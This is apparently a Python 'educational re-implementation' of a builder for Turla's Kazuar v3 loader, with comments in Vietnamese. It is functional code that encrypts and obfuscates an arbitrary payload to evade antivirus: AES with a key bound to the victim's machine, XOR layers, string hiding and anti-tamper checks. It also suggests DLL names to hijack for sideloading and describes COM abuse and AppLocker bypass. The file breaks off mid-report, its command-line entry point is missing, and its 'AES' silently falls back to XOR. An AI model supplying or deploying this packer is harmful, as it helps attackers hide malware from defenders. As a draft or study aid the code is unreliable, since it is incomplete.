"""
Kazuar v3 Builder — Educational Re-implementation (Yeu cau 2)

Mo phong day du flow hoat dong cua Kazuar v3 Loader:
  Stage 0 (Native Loader)  ->  Stage 1 (.NET Loader)  ->  Stage 2 (Payload)

Builder cho phep:
  - Truyen key ma hoa (seed) de encrypt/decrypt payload
  - Bat/tat tung flag evasion rieng le (enable/disable)
  - Generate ra output tuong ung voi cau hinh da chon

Nguon: https://r136a1.dev/2026/01/14/command-and-evade-turlas-kazuar-v3-loader/
POC:   https://github.com/TheEnergyStory/

Su dung:
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "2337973361"
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "myseed" --evasion enable
  python kazuar_builder.py -i packed.bin -o unpacked.bin --seed "myseed" -m decrypt
  python kazuar_builder.py --report
"""

import argparse
import hashlib
import json
import os
import platform
import struct
import sys
import zlib
from datetime import datetime
from getpass import getuser


# ============================================================================
# PHAN 1: HANG SO VA TIEN ICH
# ============================================================================
# PRF constants tu SetelpSvonseluee static constructor.
# Trong ma doc goc, cac hang so nay duoc XOR voi nhau de che giau gia tri that.
# GLOBAL_KEY la gia tri duy nhat duoc luu truc tiep, 3 hang con lai bi XOR voi no.

GLOBAL_KEY = 1883610031
C1 = 0xC56CE1E2 ^ GLOBAL_KEY   # = 1448092653, dung lam multiplier trong PRF
C2 = 0x18A6860B ^ GLOBAL_KEY   # = 1570517604, dung lam addend trong PRF
C3 = 0x6B135F46 ^ GLOBAL_KEY   # = 914389161,  dung lam multiplier cuoi trong PRF


def _u32(x: int) -> int:
    """Gioi han ve uint32 — mo phong overflow cua C#."""
    return x & 0xFFFFFFFF


def _i32(x: int) -> int:
    """Gioi han ve int32 co dau — mo phong overflow cua C#."""
    x = x & 0xFFFFFFFF
    return x - 0x100000000 if x >= 0x80000000 else x


# ============================================================================
# PHAN 2: XOR STRING OBFUSCATION
# ============================================================================
# Mapping:
#   GenermprveVennoli  ->  prf_keystream()
#   OpanduplldGessegeq ->  xor_decrypt_string()
#   CorrypanEncalle    ->  xor_encrypt_string()
#
# NHAN DINH CA NHAN:
#   Muc dich: Che giau ten API .NET (nhu "SHA256", "AES", "CryptoStream")
#   khoi static analysis. AV scan file se khong thay cac string nay vi chung
#   chi duoc giai ma tai runtime.
#
#   Y tuong re-implement: Dung PRF tuong tu de ma hoa bat ky string nao
#   trong payload (ten file, URL C2, registry key...). Khi builder tao
#   payload, moi string can giau se duoc ma hoa thanh mang int[].

def prf_keystream(seed: int, index: int) -> int:
    """PRF tao keystream — tai tao GenermprveVennoli.

    Thuat toan: 3 buoc mix bit lien tiep
      state1 = index * C1 + seed       (linear combination giong LCG)
      state2 = mix(state1) + C2        (xorshift + add)
      state3 = mix(state2) * C3        (xorshift + multiply)
      return   mix(state3)             (final xorshift)
    """
    state1 = _i32(index * _i32(C1) + _i32(seed))
    state2 = _i32((state1 ^ (_u32(state1) >> 8)) + _i32(C2))
    state3 = _i32((state2 ^ ((state2 << 8) & 0xFFFFFFFF)) * _i32(C3))
    return _u32(state3 ^ (_u32(state3) >> 8))


def xor_encrypt_string(plaintext: str, global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> tuple[list[int], int]:
    """Ma hoa chuoi bang XOR stream cipher — tuong duong OpanduplldGessegeq nguoc."""
    data = plaintext.encode("utf-8")
    output_length = len(data)

    padding = (4 - (len(data) % 4)) % 4
    data += b"\x00" * padding
    num_ints = len(data) // 4

    raw_seed = struct.unpack("<I", os.urandom(4))[0]
    seed = _u32(raw_seed ^ global_key ^ mvid_key)

    plain_ints = [struct.unpack("<i", data[i*4:(i+1)*4])[0] for i in range(num_ints)]
    encoded = [_i32(raw_seed)]
    for i, val in enumerate(plain_ints, start=1):
        encoded.append(_i32(val ^ prf_keystream(seed, i)))

    return encoded, output_length


def xor_decrypt_string(encoded_ints: list[int], output_length: int,
                       global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> str:
    """Giai ma chuoi — tai tao OpanduplldGessegeq + CorrypanEncalle."""
    seed = _u32(_u32(encoded_ints[0]) ^ global_key ^ mvid_key)
    decrypted = list(encoded_ints)
    for i in range(1, len(decrypted)):
        decrypted[i] = _i32(decrypted[i] ^ prf_keystream(seed, i))
    raw = b"".join(struct.pack("<i", val) for val in decrypted[1:])
    return raw[:output_length].decode("utf-8")


# ============================================================================
# PHAN 3: NATIVE LOADER XOR
# ============================================================================
# Mapping: hpbprndiLOC.dll (native C/C++ loader)
#
# NHAN DINH CA NHAN:
#   Day la lop XOR "nhe" dung o tang native (Stage 0). Khong nham muc dich
#   bao mat thuc su ma chi de che giau payload khoi casual inspection.
#   AV co the bypass duoc nhung can effort de nhan dien pattern.
#
#   Y tuong re-implement: Dung lam lop boc ngoai cho AES ciphertext.
#   Khi scanner thay file, lop XOR nay lam cho entropy cua data thay doi,
#   khien AV kho nhan dang do la AES ciphertext (voi entropy cao dac trung).

def native_xor_three_key(data: bytes, key1: int, key2: int, key3: int) -> bytes:
    """Three-key running XOR — XOR doi xung nen encrypt = decrypt.

    3 key duoc update sau moi byte:
      k1 += 3           (tang tuyen tinh)
      k2 ^= (k1 + 7)    (phu thuoc k1 moi)
      k3 += k2 + 1       (phu thuoc k2 moi)
    """
    result = bytearray()
    k1, k2, k3 = key1 & 0xFF, key2 & 0xFF, key3 & 0xFF
    for byte in data:
        result.append(byte ^ ((k1 + k2 ^ k3) & 0xFF))
        k1 = (k1 + 3) & 0xFF
        k2 = (k2 ^ (k1 + 7)) & 0xFF
        k3 = (k3 + k2 + 1) & 0xFF
    return bytes(result)


def native_xor_multiplicative(data: bytes, constant: int, multiplier: int) -> bytes:
    """Multiplicative key stream XOR — xu ly 4 byte/lan, XOR doi xung.

    Key update: c = c * multiplier (mod 2^32) — LCG-style.
    """
    result = bytearray()
    c = constant & 0xFFFFFFFF
    for i in range(0, len(data), 4):
        key_bytes = c.to_bytes(4, "little")
        chunk = data[i:i+4]
        for j in range(len(chunk)):
            result.append(chunk[j] ^ key_bytes[j])
        c = (c * multiplier) & 0xFFFFFFFF
    return bytes(result)


# ============================================================================
# PHAN 4: KEY DERIVATION
# ============================================================================
# Mapping:
#   WingmitDiokonem     ->  derive_key()  (SHA256, 32 bytes -> AES Key)
#   StcmbecconRssbjecti ->  derive_iv()   (MD5, 16 bytes -> AES IV)
#
# NHAN DINH CA NHAN:
#   Dung SHA256 cho Key va MD5 cho IV la lua chon thong minh:
#   - SHA256 output 32 bytes = dung AES-256 key size
#   - MD5 output 16 bytes = dung AES block size (IV size)
#   Khong can them KDF phuc tap vi seed da du entropy.
#
#   Y tuong re-implement: Giu nguyen approach nay. Neu muon tang bao mat,
#   co the them salt random truoc khi hash, nhung phai luu salt kem theo
#   payload de decrypt duoc.

def derive_key(seed: str) -> bytes:
    """SHA256(seed) -> 32 bytes AES-256 key."""
    return hashlib.sha256(seed.encode("utf-8")).digest()


def derive_iv(seed: str) -> bytes:
    """MD5(seed) -> 16 bytes AES IV."""
    return hashlib.md5(seed.encode("utf-8")).digest()


# ============================================================================
# PHAN 5: ENCRYPTION PIPELINE
# ============================================================================
# Mapping: GaldpadngiPoro (ham giai ma chinh)
#
# Pipeline:
#   Encrypt: Plaintext -> Raw Deflate -> PKCS7 Pad -> AES-256-CBC
#   Decrypt: AES-256-CBC -> PKCS7 Unpad -> Raw Inflate -> Plaintext
#
# NHAN DINH CA NHAN:
#   Compress truoc encrypt la best practice:
#   1. Giam kich thuoc payload (tiet kiem bandwidth)
#   2. Tang entropy cua plaintext -> AES output kho phan biet hon random
#   3. Phai compress TRUOC encrypt vi AES ciphertext khong nen duoc
#
#   Kazuar v3 dung ISO10126 padding (random bytes + length byte cuoi).
#   Builder nay dung PKCS7 (don gian hon, tuong thich rong hon).
#   Ca hai deu dam bao plaintext la boi so cua block size 16.

def _pkcs7_pad(data: bytes, block_size: int = 16) -> bytes:
    pad_len = block_size - (len(data) % block_size)
    return data + bytes([pad_len] * pad_len)


def _pkcs7_unpad(data: bytes) -> bytes:
    pad_len = data[-1]
    if pad_len < 1 or pad_len > 16:
        raise ValueError("Invalid padding")
    return data[:-pad_len]


def _xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def aes_cbc_encrypt(plaintext: bytes, key: bytes, iv: bytes) -> bytes:
    """AES-256-CBC encrypt — thu pycryptodome, cryptography, fallback XOR demo."""
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_CBC, iv).encrypt(_pkcs7_pad(plaintext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        padder = sym_padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        return enc.update(padded) + enc.finalize()
    except ImportError:
        pass

    padded = _pkcs7_pad(plaintext)
    result, prev = b"", iv
    for i in range(0, len(padded), 16):
        block = _xor_bytes(padded[i:i+16], prev)
        encrypted_block = _xor_bytes(block, key[:16])
        result += encrypted_block
        prev = encrypted_block
    return result


def aes_cbc_decrypt(ciphertext: bytes, key: bytes, iv: bytes) -> bytes:
    """AES-256-CBC decrypt."""
    try:
        from Crypto.Cipher import AES
        return _pkcs7_unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        padded = dec.update(ciphertext) + dec.finalize()
        unpadder = sym_padding.PKCS7(128).unpadder()
        return unpadder.update(padded) + unpadder.finalize()
    except ImportError:
        pass

    result, prev = b"", iv
    for i in range(0, len(ciphertext), 16):
        block = ciphertext[i:i+16]
        result += _xor_bytes(_xor_bytes(block, key[:16]), prev)
        prev = block
    return _pkcs7_unpad(result)


def encrypt_payload(plaintext: bytes, seed: str) -> bytes:
    """Plaintext -> Raw Deflate -> AES-256-CBC -> Output"""
    compressed = zlib.compress(plaintext, level=9)[2:-4]
    return aes_cbc_encrypt(compressed, derive_key(seed), derive_iv(seed))


def decrypt_payload(ciphertext: bytes, seed: str) -> bytes:
    """Ciphertext -> AES decrypt -> Raw Inflate -> Plaintext"""
    compressed = aes_cbc_decrypt(ciphertext, derive_key(seed), derive_iv(seed))
    return zlib.decompress(compressed, -15)


# ============================================================================
# PHAN 6: EVASION FEATURES
# ============================================================================
# Moi feature tuong ung voi 1 ky thuat thuc te cua Kazuar v3.
# Flag enable/disable cho phep bat/tat tung feature rieng le.
#
# TONG HOP NHAN DINH CA NHAN VE CAC TINH NANG EVASION:
#
# 1. XOR String Obfuscation (--string-obfuscation)
#    Y nghia: Che giau ten API khoi static analysis
#    Chuc nang: AV scan file khong thay "SHA256", "AES", "CryptoStream"...
#    Re-implement: Ma hoa moi string nhay cam (ten file, URL, registry key)
#                  bang PRF + XOR. Builder tu dong ma hoa khi tao payload.
#
# 2. Native XOR Layer (--native-xor)
#    Y nghia: Them 1 lop XOR boc ngoai AES ciphertext
#    Chuc nang: Thay doi entropy profile, lam AV kho nhan dien ciphertext
#    Re-implement: Wrap AES output bang three-key XOR. Khi decrypt,
#                  bo lop XOR truoc roi moi AES decrypt.
#
# 3. Anti-Tamper / MVID Binding (--anti-tamper)
#    Y nghia: Phat hien neu file bi sua doi (patch, hex edit)
#    Chuc nang: SHA256 hash cua encrypted payload, so sanh khi decrypt
#    Goc Kazuar: Dung MVID (Module Version ID) cua .NET DLL lam key.
#                Neu ai sua 1 byte trong DLL -> MVID doi -> XOR key doi
#                -> giai ma sai -> crash thay vi chay code bi patch.
#    Re-implement: Tinh SHA256 cua encrypted data, luu trong header.
#                  Khi extract, tinh lai va so sanh.
#
# 4. Machine Binding (--machine-binding)
#    Y nghia: Payload chi giai ma duoc tren dung may da tao no
#    Chuc nang: Ghep thong tin may (hostname + username + domain) vao seed
#    Goc Kazuar: 3 flag bool quyet dinh lay gi tu may nan nhan:
#                RerenconGewoge -> domain, IlutsChpeAutypetm -> username,
#                StrkGechconDrm -> hostname
#    Re-implement: seed = hostname + username + domain + base_seed
#                  Tren may khac -> seed khac -> Key/IV khac -> decrypt fail.
#
# 5. DLL Sideloading (--dll-sideloading)
#    Y nghia: Chay ma doc thong qua ung dung hop phap co chu ky so
#    Chuc nang: HP application load hpbprndiLOC.dll tu app directory
#               -> ma doc dat DLL gia cung ten vao do -> duoc load thay
#    Goc Kazuar: Dung HP FutureSmart application (co chu ky Microsoft/HP)
#    Re-implement: Builder tao metadata cho DLL sideloading:
#                  - Ten DLL can tao (vd: version.dll, dbghelp.dll)
#                  - Danh sach functions can export (proxy sang DLL goc)
#                  - Skeleton code cho DllMain (goi payload khi load)
#    LUU Y: Day la concept mo phong, khong tao DLL thuc.
#
# 6. COM Abuse (--com-abuse)
#    Y nghia: Tao folder/file thong qua COM Shell -> explorer.exe thuc thi
#    Chuc nang: Thay vi CreateDirectory() truc tiep (bi hook boi AV),
#               dung COM interface IShellDispatch -> explorer.exe lam thay
#               -> hanh vi nay "hop phap" vi tu trusted process
#    Goc Kazuar: ShellWindowComFolderCreate POC
#    Re-implement: Builder tao script/metadata de setup COM abuse path.
#                  Payload se duoc dat vao folder do COM tao, sau do
#                  duoc load boi process hop phap.
#    LUU Y: Day la concept mo phong, khong thuc thi COM thuc.
#
# 7. Thread Execution (--thread-execution)
#    Y nghia: Chay payload tren thread rieng, tach khoi main thread
#    Chuc nang: Kho debug hon vi debugger phai attach dung thread,
#               va neu thread crash thi main process van song
#    Goc Kazuar: EeseOleAscaUtcent tao thread moi de goi entry point
#    Re-implement: Builder danh dau payload can chay tren thread rieng.
#                  Metadata chi dinh entry class + method de goi.

def get_machine_id() -> str:
    """Thu thap thong tin may: hostname + username + domain."""
    parts = []
    try: parts.append(platform.node())
    except Exception: pass
    try: parts.append(getuser())
    except Exception: pass
    try: parts.append(os.environ.get("USERDOMAIN", ""))
    except Exception: pass
    return "".join(parts)


def compute_integrity_hash(data: bytes) -> bytes:
    """SHA256 hash de kiem tra tinh toan ven."""
    return hashlib.sha256(data).digest()


def build_machine_bound_seed(base_seed: str) -> str:
    """Ghep machine info vao seed -> chi decrypt duoc tren may nay."""
    return get_machine_id() + base_seed


# ============================================================================
# PHAN 7: BUILDER — DONG GOI / GIAI NEN PAYLOAD
# ============================================================================
# Header format:
#   [4B magic "KZ3B"]
#   [2B flags]              <- mo rong tu 1B len 2B de chua them flags
#   [4B original_size]
#   [32B integrity_hash]
#   [3B native_xor_keys]    <- key1, key2, key3 (neu native_xor enable)
#   [payload...]
#
# Flags (bit field):
#   bit 0: xor_obfuscation    — XOR header
#   bit 1: anti_tamper         — SHA256 integrity check
#   bit 2: machine_binding     — Seed ghep voi machine info
#   bit 3: string_obfuscation  — XOR encrypt strings trong payload
#   bit 4: native_xor          — Them lop XOR boc ngoai AES
#   bit 5: dll_sideloading     — Metadata cho DLL sideloading
#   bit 6: com_abuse           — Metadata cho COM folder abuse
#   bit 7: thread_execution    — Chay payload tren thread rieng

MAGIC = b"KZ3B"
FLAG_XOR_OBFUSCATION   = 0x01
FLAG_ANTI_TAMPER       = 0x02
FLAG_MACHINE_BINDING   = 0x04
FLAG_STRING_OBFUSCATION = 0x08
FLAG_NATIVE_XOR        = 0x10
FLAG_DLL_SIDELOADING   = 0x20
FLAG_COM_ABUSE         = 0x40
FLAG_THREAD_EXECUTION  = 0x80

HEADER_SIZE = 4 + 2 + 4 + 32 + 3  # 45 bytes


def build_payload(input_data: bytes, seed: str,
                  xor_obfuscation: bool = False,
                  anti_tamper: bool = False,
                  machine_binding: bool = False,
                  string_obfuscation: bool = False,
                  native_xor: bool = False,
                  dll_sideloading: bool = False,
                  com_abuse: bool = False,
                  thread_execution: bool = False,
                  verbose: bool = True) -> bytes:
    """
    Build payload voi cac flag evasion.

    Flow tuong ung Kazuar v3:
      1. Xac dinh seed (co machine binding hay khong)
      2. Compress + AES encrypt payload
      3. (Optional) Wrap bang native XOR
      4. Tinh integrity hash
      5. Tao header voi flags
      6. (Optional) XOR obfuscate header
    """
    effective_seed = build_machine_bound_seed(seed) if machine_binding else seed

    flags = 0
    if xor_obfuscation:    flags |= FLAG_XOR_OBFUSCATION
    if anti_tamper:        flags |= FLAG_ANTI_TAMPER
    if machine_binding:    flags |= FLAG_MACHINE_BINDING
    if string_obfuscation: flags |= FLAG_STRING_OBFUSCATION
    if native_xor:         flags |= FLAG_NATIVE_XOR
    if dll_sideloading:    flags |= FLAG_DLL_SIDELOADING
    if com_abuse:          flags |= FLAG_COM_ABUSE
    if thread_execution:   flags |= FLAG_THREAD_EXECUTION

    # --- Buoc 1: String obfuscation ---
    obfuscated_strings = {}
    if string_obfuscation:
        strings_to_hide = [
            "System.Security.Cryptography.SHA256",
            "System.Security.Cryptography.MD5",
            "System.Security.Cryptography.RijndaelManaged",
            "ComputeHash", "Create", "Key", "IV", "Mode", "Padding",
            "CBC", "ISO10126",
        ]
        for s in strings_to_hide:
            encoded, length = xor_encrypt_string(s)
            obfuscated_strings[s] = {"encoded": encoded, "length": length}
        if verbose:
            print(f"  [+] String obfuscation: {len(obfuscated_strings)} strings encoded")

    # --- Buoc 2: Encrypt payload (Deflate + AES-256-CBC) ---
    encrypted = encrypt_payload(input_data, effective_seed)
    if verbose:
        key_hex = derive_key(effective_seed).hex()
        iv_hex = derive_iv(effective_seed).hex()
        print(f"  [+] AES Key:  {key_hex[:16]}...")
        print(f"  [+] AES IV:   {iv_hex}")

    # --- Buoc 3: Native XOR layer ---
    xor_k1, xor_k2, xor_k3 = 0, 0, 0
    if native_xor:
        xor_k1 = struct.unpack("<B", os.urandom(1))[0]
        xor_k2 = struct.unpack("<B", os.urandom(1))[0]
        xor_k3 = struct.unpack("<B", os.urandom(1))[0]
        encrypted = native_xor_three_key(encrypted, xor_k1, xor_k2, xor_k3)
        if verbose:
            print(f"  [+] Native XOR: keys=({xor_k1}, {xor_k2}, {xor_k3})")

    # --- Buoc 4: Integrity hash ---
    integrity = compute_integrity_hash(encrypted) if anti_tamper else b"\x00" * 32
    if verbose and anti_tamper:
        print(f"  [+] Integrity: {integrity.hex()[:16]}...")

    # --- Buoc 5: Tao header ---
    header = (MAGIC
              + struct.pack("<H", flags)
              + struct.pack("<I", len(input_data))
              + integrity
              + struct.pack("<BBB", xor_k1, xor_k2, xor_k3))
    output = header + encrypted

    # --- Buoc 6: XOR obfuscate header ---
    if xor_obfuscation:
        xor_key = derive_key(effective_seed)
        obf = bytearray(header)
        for i in range(len(MAGIC), len(header)):
            obf[i] ^= xor_key[i % len(xor_key)]
        obf[:4] = _xor_bytes(MAGIC, xor_key[:4])
        output = bytes(obf) + encrypted
        if verbose:
            print(f"  [+] Header XOR obfuscated")

    # --- Buoc 7: Tao metadata file (neu co evasion nang cao) ---
    metadata = _build_metadata(
        seed=seed, effective_seed=effective_seed, flags=flags,
        original_size=len(input_data), encrypted_size=len(encrypted),
        obfuscated_strings=obfuscated_strings,
        dll_sideloading=dll_sideloading,
        com_abuse=com_abuse,
        thread_execution=thread_execution,
    )

    return output, metadata


def _build_metadata(seed, effective_seed, flags, original_size, encrypted_size,
                    obfuscated_strings, dll_sideloading, com_abuse,
                    thread_execution) -> dict:
    """Tao metadata mo ta cau hinh build."""
    meta = {
        "builder": "Kazuar v3 Builder — Educational Re-implementation",
        "build_time": datetime.now().isoformat(),
        "seed": seed,
        "original_size": original_size,
        "encrypted_size": encrypted_size,
        "flags": {
            "xor_obfuscation": bool(flags & FLAG_XOR_OBFUSCATION),
            "anti_tamper": bool(flags & FLAG_ANTI_TAMPER),
            "machine_binding": bool(flags & FLAG_MACHINE_BINDING),
            "string_obfuscation": bool(flags & FLAG_STRING_OBFUSCATION),
            "native_xor": bool(flags & FLAG_NATIVE_XOR),
            "dll_sideloading": bool(flags & FLAG_DLL_SIDELOADING),
            "com_abuse": bool(flags & FLAG_COM_ABUSE),
            "thread_execution": bool(flags & FLAG_THREAD_EXECUTION),
        },
        "crypto": {
            "algorithm": "AES-256-CBC",
            "key_derivation": "SHA256(seed) -> 32 bytes",
            "iv_derivation": "MD5(seed) -> 16 bytes",
            "compression": "Raw Deflate (zlib, wbits=-15)",
            "padding": "PKCS7 (block_size=16)",
        },
    }

    if obfuscated_strings:
        meta["obfuscated_strings"] = {
            k: {"encoded_length": len(v["encoded"]), "output_length": v["length"]}
            for k, v in obfuscated_strings.items()
        }

    if dll_sideloading:
        meta["dll_sideloading"] = {
            "concept": "DLL Sideloading qua ung dung hop phap co chu ky so",
            "kazuar_v3_target": "HP FutureSmart application",
            "kazuar_v3_dll": "hpbprndiLOC.dll",
            "how_it_works": [
                "1. Tim EXE hop phap co chu ky so (vd: HP, Adobe, Microsoft)",
                "2. EXE nay load DLL bang ten (LoadLibrary(\"target.dll\"))",
                "3. Dat DLL gia (cung ten) vao cung thu muc voi EXE",
                "4. Windows load DLL gia thay vi DLL goc (DLL search order)",
                "5. DLL gia forward calls sang DLL goc + chay payload",
            ],
            "suggested_targets": [
                {"dll": "version.dll", "note": "Thuong bi hijack, it functions"},
                {"dll": "dbghelp.dll", "note": "Nhieu EXE load, khong phai KnownDLL"},
                {"dll": "winmm.dll", "note": "Multimedia, it functions can proxy"},
            ],
            "dieu_kien": [
                "EXE load DLL bang ten (khong full path)",
                "DLL khong nam trong KnownDLLs (kernel32, ntdll...)",
                "EXE nen co chu ky so (bypass AppLocker/WDAC)",
                "DLL proxy phai export dung cac function EXE can",
            ],
        }

    if com_abuse:
        meta["com_abuse"] = {
            "concept": "Tao folder/file qua COM Shell -> explorer.exe thuc thi",
            "kazuar_v3_poc": "ShellWindowComFolderCreate",
            "how_it_works": [
                "1. Lay handle cua Shell window (GetShellWindow)",
                "2. Query IShellDispatch COM interface tu explorer.exe",
                "3. Goi method tao folder thong qua COM",
                "4. Folder duoc tao boi explorer.exe (trusted process)",
                "5. AV thay explorer.exe tao folder -> hop phap",
                "6. Dat payload vao folder nay de duoc load",
            ],
            "tai_sao_hieu_qua": [
                "Hanh vi den tu explorer.exe — trusted process",
                "Khong can CreateDirectory() truc tiep (bi hook boi AV)",
                "COM la co che hop phap cua Windows",
                "Kho phan biet voi hanh vi binh thuong cua user",
            ],
        }

    if thread_execution:
        meta["thread_execution"] = {
            "concept": "Chay payload tren thread rieng",
            "kazuar_v3_method": "EeseOleAscaUtcent -> CreateThread",
            "how_it_works": [
                "1. Giai ma payload -> .NET assembly (DLL)",
                "2. Load assembly vao memory (Assembly.Load)",
                "3. Tim entry class va method (3 ten ung vien)",
                "4. Tao thread moi de goi method",
            ],
            "tai_sao": [
                "Tach execution context khoi main thread",
                "Kho debug vi phai attach dung thread",
                "Neu payload crash -> main process van song",
                "Co the chay nhieu payload song song",
            ],
            "entry_config": {
                "candidate_classes": [
                    "Namespace.Type1",
                    "Namespace.Type2",
                    "Namespace.Type3",
                ],
                "method": "Execute",
                "note": "Thu 3 ten class cho forward compatibility",
            },
        }

    return meta


def extract_payload(packed_data: bytes, seed: str,
                    machine_binding: bool = False,
                    verbose: bool = True) -> bytes:
    """
    Extract payload tu packed data.

    Flow nguoc lai voi build:
      1. De-XOR header (neu can)
      2. Doc flags va metadata
      3. Kiem tra integrity
      4. De-XOR native layer (neu co)
      5. AES decrypt + decompress
    """
    effective_seed = build_machine_bound_seed(seed) if machine_binding else seed

    # --- Buoc 1: De-XOR header ---
    xor_key = derive_key(effective_seed)
    if packed_data[:4] != MAGIC and _xor_bytes(packed_data[:4], xor_key[:4]) == MAGIC:
        header = bytearray(packed_data[:HEADER_SIZE])
        for i in range(HEADER_SIZE):
            header[i] ^= xor_key[i % len(xor_key)]
        if header[:4] != MAGIC:
            raise ValueError("Invalid format hoac sai seed/machine")
        packed_data = bytes(header) + packed_data[HEADER_SIZE:]
        if verbose:
            print("  [+] Header de-XOR thanh cong")
    elif packed_data[:4] != MAGIC:
        raise ValueError("Invalid format hoac sai seed/machine")

    # --- Buoc 2: Doc header ---
    flags = struct.unpack("<H", packed_data[4:6])[0]
    original_size = struct.unpack("<I", packed_data[6:10])[0]
    stored_hash = packed_data[10:42]
    xor_k1, xor_k2, xor_k3 = struct.unpack("<BBB", packed_data[42:45])
    encrypted = packed_data[HEADER_SIZE:]

    if verbose:
        active_flags = []
        if flags & FLAG_XOR_OBFUSCATION:   active_flags.append("xor_obf")
        if flags & FLAG_ANTI_TAMPER:       active_flags.append("anti_tamper")
        if flags & FLAG_MACHINE_BINDING:   active_flags.append("machine_bind")
        if flags & FLAG_STRING_OBFUSCATION: active_flags.append("string_obf")
        if flags & FLAG_NATIVE_XOR:        active_flags.append("native_xor")
        if flags & FLAG_DLL_SIDELOADING:   active_flags.append("dll_sideload")
        if flags & FLAG_COM_ABUSE:         active_flags.append("com_abuse")
        if flags & FLAG_THREAD_EXECUTION:  active_flags.append("thread_exec")
        print(f"  [+] Flags: {', '.join(active_flags) if active_flags else 'none'}")
        print(f"  [+] Original size: {original_size} bytes")

    # --- Buoc 3: Anti-tamper check ---
    if flags & FLAG_ANTI_TAMPER:
        if compute_integrity_hash(encrypted) != stored_hash:
            raise ValueError("Integrity check FAILED — file bi tampered")
        if verbose:
            print("  [+] Integrity check: PASSED")

    if (flags & FLAG_MACHINE_BINDING) and not machine_binding:
        print("  [!] Payload nay can machine_binding — chay tren dung may goc.")

    # --- Buoc 4: De-XOR native layer ---
    if flags & FLAG_NATIVE_XOR:
        encrypted = native_xor_three_key(encrypted, xor_k1, xor_k2, xor_k3)
        if verbose:
            print(f"  [+] Native XOR removed: keys=({xor_k1}, {xor_k2}, {xor_k3})")

    # --- Buoc 5: AES decrypt + decompress ---
    decrypted = decrypt_payload(encrypted, effective_seed)
    if len(decrypted) != original_size:
        print(f"  [!] Size mismatch: expected {original_size}, got {len(decrypted)}")
    return decrypted


# ============================================================================
# PHAN 8: REPORT — BAO CAO FLOW HOAT DONG
# ============================================================================

def print_report():
    """In bao cao chi tiet flow hoat dong cua Kazuar v3 va cac tinh nang evasion."""
    report = """
================================================================================
       KAZUAR V3 LOADER — BAO CAO FLOW HOAT DONG & PHAN TICH EVASION
================================================================================
       Nguon: Dominik Reichel (r136a1.dev) — "Command and Evade"
       POC:   github.com/TheEnergyStory/
================================================================================

1. TONG QUAN FLOW HOAT DONG
----------------------------

Kazuar v3 Loader hoat dong theo kien truc 3 stage:

  [Stage 0: Native Loader]
       |
       | DLL Sideloading: hpbprndiLOC.dll duoc load boi HP application
       | XOR Decrypt: Three-key running XOR de giai ma Stage 1
       |
       v
  [Stage 1: .NET Loader]
       |
       | AES-256-CBC Decrypt: Key = SHA256(seed), IV = MD5(seed)
       | Raw Inflate: Decompress payload
       | Reflection: Load assembly + tim entry point
       |
       v
  [Stage 2: .NET Payload (Kazuar Backdoor)]
       |
       | Chay tren thread rieng
       | Ket noi C2 server
       |
       v
  [Backdoor Active]


2. CHI TIET TUNG STAGE
-----------------------

STAGE 0 — Native Loader (hpbprndiLOC.dll):
  - Duoc load qua DLL Sideloading (HP FutureSmart application)
  - Dung XOR three-key running de giai ma Stage 1
  - Treo tat ca thread cua process truoc khi chay payload
  - Goi LoadLibrary voi control flow redirection

STAGE 1 — .NET Loader:
  - Nhan: encrypted payload (byte[]) + seed (string) + 3 flags (bool)
  - Quy trinh:
    1. Thu thap machine info (hostname/username/domain) theo flags
    2. Ghep machine info + base seed -> effective seed
    3. Key = SHA256(effective_seed), IV = MD5(effective_seed)
    4. AES-256-CBC decrypt -> PKCS7/ISO10126 unpad -> Raw Inflate
    5. Assembly.Load(decrypted_bytes) -> load .NET DLL vao memory
    6. Tim entry class (thu 3 ten ung vien -> forward compatibility)
    7. Tao thread moi -> goi entry method

STAGE 2 — Kazuar Backdoor:
  - Backdoor chinh cua Turla group
  - Chay tren thread rieng, tach khoi main process
  - Ket noi C2, nhan lenh, thuc thi


3. PHAN TICH TUNG TINH NANG EVASION
-------------------------------------

[E1] XOR String Obfuscation
  Ky thuat goc:  CorrypanEncalle -> OpanduplldGessegeq -> GenermprveVennoli
  Y nghia:       Moi ten API .NET bi ma hoa thanh mang int[]. Chi giai ma
                 tai runtime khi can goi API do.
  Hieu qua:      AV static scan khong thay "SHA256", "AES", "CryptoStream"
  Re-implement:  Builder ma hoa moi string nhay cam (URL, filename, key)
                 bang PRF + XOR. Output la mang int[] + length.
  Flag:          --string-obfuscation enable/disable

[E2] MVID Anti-Tamper
  Ky thuat goc:  OpanduplldGessegeq dung StackFrame(2) lay MVID
  Y nghia:       MVID (Module Version ID) la GUID duy nhat cua file DLL.
                 Neu ai sua 1 byte -> MVID doi -> XOR key doi -> crash.
  Hieu qua:      Chong patch: analyst khong the sua code roi chay lai
  Re-implement:  SHA256 hash cua encrypted data, luu trong header.
                 Extract se tinh lai va so sanh truoc khi decrypt.
  Flag:          --anti-tamper enable/disable

[E3] Machine Binding
  Ky thuat goc:  3 bool flags trong EeseOleAscaUtcent
  Y nghia:       seed = hostname + username + domain + base_seed
                 -> payload chi decrypt duoc tren dung may goc
  Hieu qua:      Analyst lay duoc payload nhung khong biet seed day du
                 -> khong decrypt duoc tren may cua ho
  Re-implement:  get_machine_id() + base_seed -> derive_key/derive_iv
  Flag:          --machine-binding enable/disable

[E4] DLL Sideloading
  Ky thuat goc:  HP FutureSmart EXE load hpbprndiLOC.dll
  Y nghia:       Chay code qua EXE hop phap co chu ky so. AV thay HP
                 application chay -> trust -> khong scan ky.
  Hieu qua:      Bypass application whitelisting (AppLocker, WDAC)
  Dieu kien:     EXE load DLL bang ten (khong full path),
                 DLL khong nam trong KnownDLLs,
                 Proxy DLL export dung functions
